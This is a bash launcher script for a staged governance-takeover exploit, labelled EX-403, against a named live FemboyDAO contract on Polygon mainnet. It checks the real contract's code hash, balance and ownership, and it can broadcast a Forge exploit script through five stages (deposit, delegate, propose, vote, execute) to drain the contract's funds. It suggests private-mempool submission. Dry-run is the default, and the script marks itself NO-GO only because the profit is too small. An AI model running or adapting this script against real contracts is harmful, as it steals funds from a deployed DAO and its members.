#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"

RPC_URL="${RPC_URL:-https://polygon.gateway.tenderly.co}"
export RPC_URL
ERECTER="0x0e71c6F851C03d0a920097c66d704F6cAC0AAe66"
FEM="0x0f539d2d606a88895020De69E6CE32669f7Adcb2"
ACTIVATOR="0xFf994Ed48952BC9221bEe1e278c1bCA39443CC7C"
TIMELOCK="0xd61393A01B1327047dde3027DcEa0B33599d81Dd"
CONFIRM="YES_I_UNDERSTAND_EX403_NO_GO"
STAGE="${STAGE:-0}"
DEPOSIT_WEI="${DEPOSIT_WEI:-51000000000000000}"

echo "== EX-403 FemboyDAO Polygon governance drain demo (NO-GO; dry-run default) =="
CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
if [[ "$CHAIN_ID" != "137" ]]; then echo "ABORT: chain id $CHAIN_ID != 137"; exit 1; fi

CODE="$(cast code "$ERECTER" --rpc-url "$RPC_URL")"
CODE_SIZE=$(( (${#CODE} - 2) / 2 ))
if [[ "$CODE_SIZE" != "3257" ]]; then echo "ABORT: FemErecter code size $CODE_SIZE != 3257"; exit 1; fi
CODEHASH="$(cast keccak "$CODE")"
if [[ "${CODEHASH,,}" != "0x607287b3c6d8abb0fe509e2b2fd8231adbd150af3d675675f524bda11e234635" ]]; then
  echo "ABORT: FemErecter codehash $CODEHASH changed"; exit 1
fi
BAL="$(cast balance "$ERECTER" --rpc-url "$RPC_URL")"
if [[ "$BAL" != "1200000000000000000" ]]; then echo "ABORT: FemErecter balance $BAL != 1.2 POL"; exit 1; fi
STATE="$(cast call "$ERECTER" 'state()(uint8)' --rpc-url "$RPC_URL" | awk '{print $1}')"
if [[ "$STATE" != "4" ]]; then echo "ABORT: state() $STATE != 4 FAILURE"; exit 1; fi
CLAIMED="$(cast call "$ERECTER" 'ethClaimed()(bool)' --rpc-url "$RPC_URL" | tr -d '\n')"
if [[ "$CLAIMED" != "false" ]]; then echo "ABORT: ethClaimed $CLAIMED != false"; exit 1; fi
OWNER="$(cast call "$ERECTER" 'owner()(address)' --rpc-url "$RPC_URL" | tr -d '\n')"
if [[ "${OWNER,,}" != "${TIMELOCK,,}" ]]; then echo "ABORT: owner $OWNER != Timelock"; exit 1; fi
GOV_TL="$(cast call 0xdEAd563D89986F0409d216C0F14Ebe4a00A223B1 'timelock()(address)' --rpc-url "$RPC_URL" | tr -d '\n')"
if [[ "${GOV_TL,,}" != "${ACTIVATOR,,}" ]]; then echo "ABORT: Governess timelock $GOV_TL != Activator"; exit 1; fi
GAS_PRICE="$(cast gas-price --rpc-url "$RPC_URL")"
echo "Preflight OK: chain=137 FemErecter=$ERECTER size=$CODE_SIZE codehash=$CODEHASH balanceWei=$BAL state=4(FAILURE) ethClaimed=false gasPriceWei=$GAS_PRICE"
echo "NOTE: VERDICT NO-GO — gross 1.2 POL = 0.0645 USD; net after gas 0.0461 USD pre-bridge; all-in negative after bridge; under 5 USD. Maturity if run: ~2.34 days (vote ~8.18h + timelock 48h)."

if [[ "${CONFIRM_BROADCAST:-}" == "$CONFIRM" ]]; then
  if [[ -z "${PRIVATE_KEY:-}" ]]; then echo "ABORT: PRIVATE_KEY env var required for broadcast"; exit 2; fi
  if [[ "$STAGE" == "0" ]]; then echo "ABORT: set STAGE=1..5 for broadcast (preflight with STAGE=0 is dry-run)"; exit 2; fi
  echo "WARNING: broadcasting EX-403 NO-GO demo STAGE=$STAGE DEPOSIT_WEI=$DEPOSIT_WEI. Prefer private RPC/bloXroute polygon_private_tx."
  STAGE="$STAGE" DEPOSIT_WEI="$DEPOSIT_WEI" forge script script/FemboyDaoExploitDemo.s.sol:FemboyDaoExploitDemo --rpc-url "$RPC_URL" --broadcast -vvvv
else
  echo "DRY-RUN mode (default). No transaction will be sent."
  echo "Stage order: 1 setters+deposit+delegate; 2 FUNDS_PENDING+activate+propose; 3 castVote (after snapshot); 4 queue (after ~8.18h voting); 5 execute (after 48h timelock)."
  echo "To broadcast after reading REPORT.md: CONFIRM_BROADCAST=$CONFIRM PRIVATE_KEY=<env> STAGE=<1..5> bash submit.sh"
  STAGE="$STAGE" DEPOSIT_WEI="$DEPOSIT_WEI" forge script script/FemboyDaoExploitDemo.s.sol:FemboyDaoExploitDemo --rpc-url "$RPC_URL" --sender 0x0000000000000000000000000000000000000001 -vvv
fi
